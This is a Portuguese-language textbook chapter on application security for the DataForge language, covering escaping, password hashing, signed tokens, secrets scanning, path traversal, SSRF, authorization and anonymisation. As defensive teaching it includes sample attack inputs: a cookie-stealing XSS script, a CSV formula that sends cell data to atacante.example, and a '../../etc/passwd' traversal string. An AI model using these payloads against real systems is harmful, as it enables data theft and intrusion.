# Segurança

Um programa que funciona para o usuário honesto ainda não está pronto.
Ele precisa resistir ao usuário desonesto: o que digita um comando SQL
no campo de nome, o que tenta ler um arquivo do servidor trocando o nome
de um download, o que adivinha senhas fracas, o que guarda o token de
outra pessoa. Este capítulo apresenta os princípios de segurança que
todo programador precisa conhecer e as ferramentas que o DataForge
oferece para cada ameaça.

## Princípios

Quatro princípios orientam todo o resto.

**Nunca confie na entrada.** Tudo o que vem de fora (o que o usuário
digita, os parâmetros de uma URL, os cabeçalhos HTTP, o conteúdo de um
arquivo enviado, a resposta de outra API) pode ter sido escrito por um
atacante. Valide formato e tamanho na fronteira, antes de usar.

**Escape na saída, pelo destino.** Um mesmo texto é perigoso de formas
diferentes conforme onde vai parar: numa página HTML, num comando SQL,
numa linha de log, numa planilha. A proteção certa depende do destino.

**Menor privilégio.** Cada parte do sistema deve ter só o poder de que
precisa. Um relatório não precisa apagar tabelas; um plugin de
formatação não precisa abrir conexões de rede.

**Defesa em profundidade.** Nenhuma camada é perfeita. Validação na
entrada, escape na saída, permissões no banco e um proxy na frente
juntos tornam um ataque caro, mesmo que uma das camadas falhe.

## Injeção: dados que viram comandos

A família de ataques mais comum é a **injeção**: um dado é colocado onde
será interpretado como comando. O capítulo {{cap:23-banco-de-dados}} mostrou a **injeção de
SQL** e a defesa: passar os valores como parâmetros (`?`), nunca
concatenar. A mesma ideia vale para comandos do sistema: passe os
argumentos como lista, e não como uma linha de texto que o *shell*
interpreta.

## Escapar pelo destino

O módulo `Arcane.Seguranca` tem uma função de escape para cada destino:

```dataforge
adopt Arcane.Seguranca as Seg

nome := "<script>roubar(document.cookie)</script>"
out Seg.escapar_html(nome)

celula := "=HYPERLINK(\"http://atacante.example/?d=\"&A1)"
out Seg.escapar_csv(celula)

mensagem := "login ok\n2026-12-05 admin logou"
out Seg.escapar_log(mensagem)
```

Cada uma fecha um ataque diferente:

| Destino | Ataque | O que o escape faz |
|---|---|---|
| HTML | **XSS**: o texto vira um `<script>` que roda no navegador de quem vê a página | troca `<`, `>`, `&` e aspas por entidades |
| CSV | **injeção de fórmula**: o Excel executa a célula que começa com `=`, `+`, `-` ou `@` | prefixa com um apóstrofo |
| log | **forja de log**: uma quebra de linha cria um evento falso no registro | escapa a quebra |
| atributo HTML | um valor sem aspas termina no primeiro espaço e abre outro atributo | escapa também espaços e o sinal de igual |
| shell | o texto vira parte do comando | envolve em aspas seguras |

Os templates do Kiln e todos os componentes da Vitrine escapam HTML
automaticamente. O risco aparece quando se monta HTML à mão.

## Senhas

Uma senha **nunca** é guardada como texto, nem cifrada (quem tem a chave
lê todas). Guarda-se um **resumo** (*hash*) feito por uma função
deliberadamente **lenta** e que consome memória, para que adivinhar por
tentativa e erro seja caro. `Crypto.hash_password` usa o scrypt, com um
**sal** aleatório por senha, de modo que duas pessoas com a mesma senha
têm resumos diferentes:

```dataforge
adopt Arcane.Crypto as Crypto

guardado := Crypto.hash_password("cavalo-correto-bateria")
out guardado.startswith("scrypt")
out Crypto.verify_password("cavalo-correto-bateria", guardado)
out Crypto.verify_password("cavalo-errado", guardado)
out Crypto.hash_password("abc") isnt Crypto.hash_password("abc")
```

E antes de aceitar uma senha nova, confira a força dela:

```dataforge
adopt Arcane.Seguranca as Seg

cycle senha in ["123456", "Verao2026", "cavalo-correto-bateria-grampo-42"]:
    f := Seg.forca_da_senha(senha)
    out $"{senha:<34} {f["rotulo"]:<12} nota {f["nota"]}"
```

A função detecta as senhas mais usadas do mundo, sequências de teclado e
falta de variedade, e devolve os problemas encontrados para mostrar ao
usuário. Senhas longas feitas de palavras são fortes e fáceis de
lembrar; trocas obrigatórias frequentes e regras de símbolos levam as
pessoas a senhas previsíveis.

Mais duas defesas completam o login: **limitar tentativas** (um atacante
que pode tentar mil senhas por segundo acaba acertando; `Seg.tentativas`
e o `rate_limit` do Kiln impedem isso) e o **segundo fator**: códigos
TOTP, os do aplicativo autenticador, com `Seg.totp_segredo`,
`Seg.totp_uri` (para o QR code) e `Seg.totp_conferir`.

## Tokens assinados

Depois do login, o servidor precisa reconhecer o usuário nos próximos
pedidos, e links de "confirmar e-mail" ou "redefinir senha" precisam
provar que foram emitidos pelo sistema. A ferramenta é o **token
assinado**: um dado com uma assinatura feita com uma chave secreta.
Qualquer alteração invalida a assinatura.

```dataforge
adopt Arcane.Seguranca as Seg

chave := Seg.chave_de_assinatura()
token := Seg.assinar({"usuario": 7}, chave, "redefinir-senha")

lido := Seg.ler_assinado(token, chave, 3600, "redefinir-senha")
out lido["valor"]

monitor:
    Seg.ler_assinado(token + "x", chave, 3600, "redefinir-senha")
handle Error as e:
    out "token adulterado:", e.type

monitor:
    Seg.ler_assinado(token, chave, 3600, "confirmar-email")
handle Error as e:
    out "propósito errado:", e.type
```

Dois detalhes que quase todo mundo esquece. O **prazo**: um link de
redefinição de senha deve valer minutos, e não para sempre (o 3600 acima
é uma hora). E o **propósito**: sem ele, o token que confirma um e-mail
serviria também para redefinir a senha, porque os dois são assinados com
a mesma chave. O propósito entra na assinatura, e um token de outro
propósito é recusado.

## Segredos

Chaves de API, senhas de banco e chaves de assinatura são **segredos**.
Três regras:

1. **Nunca no código.** Um segredo no código vai para o controle de
   versão, e de lá para todo mundo que tiver acesso ao repositório,
   para sempre. Segredos vêm de variáveis de ambiente ou de um cofre.
2. **Nunca no log.** O tipo `Segredo` esconde o valor ao ser impresso; é
   preciso pedi-lo explicitamente com `revelar()`, o que torna o
   vazamento uma linha visível numa revisão de código.
3. **Se vazou, troque.** Um segredo que apareceu num lugar público deve
   ser considerado comprometido, e substituído.

```dataforge
adopt Arcane.Seguranca as Seg

chave_api := Seg.segredo("sk-live-abc123")
out "configuração:", chave_api
out "para usar de fato:", chave_api.revelar().startswith("sk-")
```

O comando `dataforge seguranca` varre um projeto procurando segredos
esquecidos no código e nos arquivos de configuração. Ele reconhece os
formatos de dezenas de provedores, e cala sobre valores que se anunciam
como exemplo (`"sua-senha-aqui"`) e sobre credenciais de `localhost` em
testes, para não gerar alarmes falsos:

```dataforge
adopt Arcane.Seguranca as Seg

codigo := """
chave_aws := "AKIAIOSFODNN7ABCDEFG"
senha_exemplo := "sua-senha-aqui"
"""
cycle achado in Seg.procurar_segredos(codigo):
    out achado["tipo"], "na linha", achado["linha"], "-", achado["trecho"]
```

## Arquivos e caminhos

Uma rota que serve arquivos pelo nome (`/baixar?arquivo=relatorio.pdf`)
é um convite ao ataque de **travessia de caminho**: um nome como
`../../etc/passwd` sai da pasta permitida e lê qualquer arquivo do
servidor.

```dataforge
adopt Arcane.Seguranca as Seg

out Seg.nome_de_arquivo_seguro("../../etc/passwd")
out Seg.nome_de_arquivo_seguro("relatório final (v2).pdf")
monitor:
    out Seg.caminho_seguro("/srv/downloads", "../../etc/passwd")
handle Error as e:
    out "recusado:", e.type
```

`nome_de_arquivo_seguro` limpa um nome recebido de fora, e
`caminho_seguro` garante que o caminho resultante fica **dentro** da
pasta base. O upload do Kiln (`Kiln.salvar_upload`) aplica as duas
coisas, e ainda confere tamanho e extensão.

## Requisições para fora: SSRF

Um recurso que busca uma URL fornecida pelo usuário ("importe a imagem
deste endereço") pode ser usado para fazer o **servidor** acessar
endereços internos, que o atacante não alcança de fora: o banco de
dados, o painel administrativo, o serviço de metadados da nuvem que
entrega credenciais. Esse ataque se chama **SSRF**. A defesa é recusar
endereços privados:

```dataforge
adopt Arcane.Seguranca as Seg

cycle ip in ["127.0.0.1", "10.0.0.5", "169.254.169.254", "8.8.8.8"]:
    out ip, "privado?", Seg.host_privado(ip)
```

`Seg.url_segura` faz a conferência completa: resolve o nome do domínio
antes de decidir (porque um domínio pode apontar para `127.0.0.1`) e
devolve o IP resolvido, para que a requisição use exatamente o endereço
conferido.

## Autorização

**Autenticação** responde "quem é você?". **Autorização** responde "você
pode fazer isto?". Espalhar `given usuario["papel"] is "admin"` por
cinquenta arquivos é a receita para o esquecimento: a permissão que
ficou para trás não dá erro, fica permitindo. `Arcane.Politica`
centraliza as decisões, nega por padrão, e diz **por que** decidiu:

```dataforge
adopt Arcane.Politica as Pol

regras := Pol.motor("loja")
regras.papel("atendente", ["pedido:ler"])
regras.papel("gerente", ["pedido:aprovar"], herda := ["atendente"])
regras.negar("bia", "pedido:ler", "pedido-42", "conflito de interesse")

ana := {"id": "ana", "papeis": ["gerente"]}
bia := {"id": "bia", "papeis": ["atendente"]}

casos := [
    [ana, "pedido:aprovar", void],
    [bia, "pedido:aprovar", void],
    [bia, "pedido:ler", "pedido-1"],
    [bia, "pedido:ler", "pedido-42"],
]
cycle caso in casos:
    d := regras.pode(caso[0], caso[1], caso[2])
    quem, acao, recurso := caso[0]["id"], caso[1], caso[2] ?? ""
    out $"{quem} {acao} {recurso}: {d["permitido"]} ({d["motivo"]})"
```

Três garantias: o padrão é **negar** (uma ação nova nasce proibida para
todos, até alguém permitir); uma **negação vence** qualquer permissão
(a exceção "esta pessoa, neste pedido, não" não é apagada por um papel
amplo); e cada decisão traz o **motivo**, que é o que uma auditoria
precisa.

## Código de terceiros: o cofre de capacidades

Rodar código que você não escreveu (um plugin, uma regra configurável,
um script de um cliente) exige limitar o que ele alcança.
`Arcane.Capacidade` executa uma ação num **cofre**: os módulos que dão
acesso ao mundo (arquivos, rede, processos, banco, as pontes para outras
linguagens) só podem ser adotados se a capacidade correspondente for
concedida.

```dataforge
adopt Arcane.Capacidade as Cap

action plugin_honesto():
    yield [n * n cycle n in range(5)]

action plugin_curioso():
    adopt Arcane.IO as IO
    yield IO.read("/etc/hosts")

out Cap.executar(plugin_honesto, [])
monitor:
    Cap.executar(plugin_curioso, [])
handle Error as e:
    out "recusado:", e.mensagem
out "com a capacidade:", typeof(Cap.executar(plugin_curioso, ["arquivos"]))
```

O cofre bloqueia a **autoridade ambiente**, o que o código alcança por
conta própria. Ele não tira o que foi **entregue**: se você passar um
arquivo aberto para o plugin, ele pode usá-lo. É assim que sistemas de
capacidades funcionam, e o módulo documenta os seus limites em
`Cap.limites()`, para que ninguém o confunda com um isolamento completo
de processo.

## Dados pessoais

Leis de proteção de dados, como a LGPD no Brasil, exigem cuidado com
dados pessoais: coletar só o necessário, proteger o que se guarda, não
expor em logs e relatórios. Duas ferramentas ajudam no dia a dia:

```dataforge
adopt Arcane.Seguranca as Seg

linha_de_log := "pedido 991 de Ana, CPF 123.456.789-09, ana@exemplo.com"
out Seg.mascarar_pii(linha_de_log)
```

E o módulo `Arcane.Privacidade` vai além: pseudonimiza identificadores
com uma chave (um resumo sem chave de um CPF é reversível por força
bruta, porque há poucos CPFs possíveis), generaliza dados para
anonimizar relatórios, controla consentimento por finalidade e prazos de
retenção.

## Uma lista de verificação

Antes de publicar um sistema, confira:

- [ ] Toda consulta SQL usa parâmetros.
- [ ] Toda saída HTML é escapada (templates e Vitrine fazem isso).
- [ ] Senhas são guardadas com `hash_password`, nunca em texto.
- [ ] O login limita tentativas; o administrador tem segundo fator.
- [ ] Tokens têm prazo e propósito.
- [ ] Nenhum segredo está no código (`dataforge seguranca`).
- [ ] Nomes de arquivo e caminhos vindos de fora passam por
  `nome_de_arquivo_seguro` e `caminho_seguro`.
- [ ] URLs fornecidas pelo usuário passam por `url_segura`.
- [ ] Permissões são decididas num lugar só, negando por padrão.
- [ ] Logs não contêm senhas, tokens nem dados pessoais completos.
- [ ] O servidor roda atrás de um proxy com HTTPS, e com cabeçalhos de
  segurança (`Kiln.secure_headers`).

## Na prática: anonimizar antes de analisar

A Lei Geral de Proteção de Dados pede que se use o mínimo de dado pessoal
necessário para cada finalidade. Para uma análise de vendas por perfil, o
nome e o CPF não são necessários, mas a idade e a região podem ser. O
`Arcane.Privacidade` traz as três operações que fazem essa passagem:
**minimizar** (ficar só com os campos necessários), **pseudonimizar**
(trocar o identificador por um código que não se desfaz sem a chave) e
**generalizar** (tirar precisão dos campos que, juntos, identificam
alguém):

```dataforge
adopt Arcane.Privacidade as Priv

clientes := [
    {"nome": "Ana Lima", "cpf": "123.456.789-09", "idade": 34,
     "cep": "50030-230", "gasto": 820.0},
    {"nome": "Bruno Reis", "cpf": "987.654.321-00", "idade": 37,
     "cep": "50030-110", "gasto": 310.0},
    {"nome": "Carla Dias", "cpf": "111.222.333-44", "idade": 52,
     "cep": "52020-040", "gasto": 1290.0},
    {"nome": "Davi Melo", "cpf": "555.666.777-88", "idade": 58,
     "cep": "52020-310", "gasto": 640.0},
]
chave := "chave-guardada-fora-do-codigo"

analise := []
cycle c in clientes:
    linha := Priv.minimizar(c, ["idade", "cep", "gasto"])
    codigo := Priv.pseudonimizar(c["cpf"], chave, "analise-vendas")
    linha["cliente"] := codigo
    linha["idade"] := Priv.generalizar(c["idade"], "idade")
    linha["cep"] := Priv.generalizar(c["cep"], "cep")
    analise.append(linha)

cycle l in analise:
    out l
out Priv.k_anonimato(analise, ["idade", "cep"])
```

O **k-anonimato** responde à pergunta que decide se a anonimização
funcionou: qual é o menor grupo de pessoas indistinguíveis pelos campos
que sobraram? Com `k = 2`, cada combinação de faixa de idade e começo de
CEP corresponde a pelo menos duas pessoas, e quem conhece a idade e o CEP
de um vizinho não consegue achar a linha dele. A chave da
pseudonimização, num sistema real, vem de um cofre de segredos, nunca do
código.

## Resumo

- Nunca confie na entrada; escape na saída de acordo com o destino.
- Senhas com `hash_password` (scrypt, sal); força conferida; tentativas
  limitadas; segundo fator para quem tem poder.
- Tokens assinados com prazo e propósito.
- Segredos fora do código, escondidos em logs, trocados quando vazam.
- Caminhos e URLs vindos de fora são conferidos contra travessia e SSRF.
- Autorização centralizada, negando por padrão; código de terceiros
  num cofre de capacidades.

## Para revisar

1. Qual a diferença entre pseudonimizar e anonimizar?
2. O que o k-anonimato mede?
3. Por que a chave da pseudonimização não pode estar no código?

## Exercícios

1. Escreva uma rota Kiln de cadastro que recuse senhas fracas, guarde o
   resumo com `hash_password`, e uma rota de login que confira.
2. Gere um link de redefinição de senha válido por 15 minutos e
   demonstre que ele não serve para outro propósito.
3. Escreva uma rota de download que só sirva arquivos de uma pasta, e
   tente quebrá-la com `../`.
4. Monte uma política com três papéis para um sistema escolar (aluno,
   professor, coordenador) e teste cinco decisões.
5. Rode `dataforge seguranca` num dos seus projetos e explique cada
   achado.
